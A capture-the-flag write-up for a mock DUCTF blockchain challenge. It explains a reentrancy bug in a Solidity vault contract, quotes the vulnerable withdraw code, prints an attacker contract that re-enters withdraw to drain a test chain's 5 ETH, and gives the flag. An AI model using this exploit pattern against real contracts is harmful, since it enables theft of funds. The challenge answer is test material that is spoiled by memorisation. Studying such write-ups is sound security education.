===============================================================================
DUCTF 2026 Mock - A Box on the Padma Bank Writeup
Category: Blockchain
Points: 500
Author: NomanProdhan
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
The PadmaVault keeps each depositor's balance internally. The goal is to empty
the vault and request the flag once its native ETH balance reaches zero.

FILES PROVIDED:
---------------
- Challenge description
- Live JSON-RPC instance

SOLUTION:
---------

1. INITIAL RECONNAISSANCE

   The instance homepage exposed an Anvil-compatible JSON-RPC endpoint on chain
   ID `31337`, a funded test wallet, and the PadmaVault contract address. The
   vault initially held 5 ETH.

2. RECOVER THE CONTRACT INTERFACE

   `eth_getCode` showed these relevant selectors:

   - `deposit()` (`0xd0e30db0`)
   - `withdraw(uint256)` (`0x2e1a7d4d`)
   - `balanceOf(address)` (`0x70a08231`)

3. IDENTIFY THE REENTRANCY BUG

   The `withdraw` routine performs its external ETH transfer before updating
   `balances[msg.sender]`:

   ```solidity
   require(balances[msg.sender] >= amount);
   (bool ok,) = msg.sender.call{value: amount}("");
   require(ok, "transfer failed");
   balances[msg.sender] -= amount;
   ```

   This lets a receiving contract call `withdraw` again while its recorded
   balance is still unchanged. The final debit also compiles to an unchecked
   subtraction, so the repeated post-call debits do not revert after the
   reentrant transfers have emptied the vault.

4. BUILD THE ATTACKER CONTRACT

   The attacker deposits 1 ETH, starts a 1 ETH withdrawal, and uses its
   `receive()` function to keep withdrawing 1 ETH while the vault has enough
   ETH remaining:

   ```solidity
   function attack() external payable {
       unit = msg.value;
       vault.deposit{value: unit}();
       vault.withdraw(unit);
   }

   receive() external payable {
       if (address(vault).balance >= unit) {
           vault.withdraw(unit);
       }
   }
   ```

5. DRAIN AND VERIFY

   Deploying the attacker and calling `attack()` with 1 ETH caused six nested
   1 ETH transfers: the initial 5 ETH vault balance plus the attacker's 1 ETH
   deposit. The successful attack transaction was
   `0xc91f0b1e819e1f28a0bfac9a4683d039197ea247430b03c0ac1e8491776617e5`.

   Finally, `eth_getBalance(vault, "latest")` returned `0x0`, and the `/flag`
   endpoint released the flag.

TOOLS USED:
-----------
- curl / JSON-RPC
- Solidity (`solc`)
- Python with `eth-account`
- Anvil-compatible Ethereum node

FLAG: DUCTF{7He_M1DNigh7_F3RRY_Drain3d_everY_Co1n_tH3_Co0pera7iVe_3v3R_5aVed}
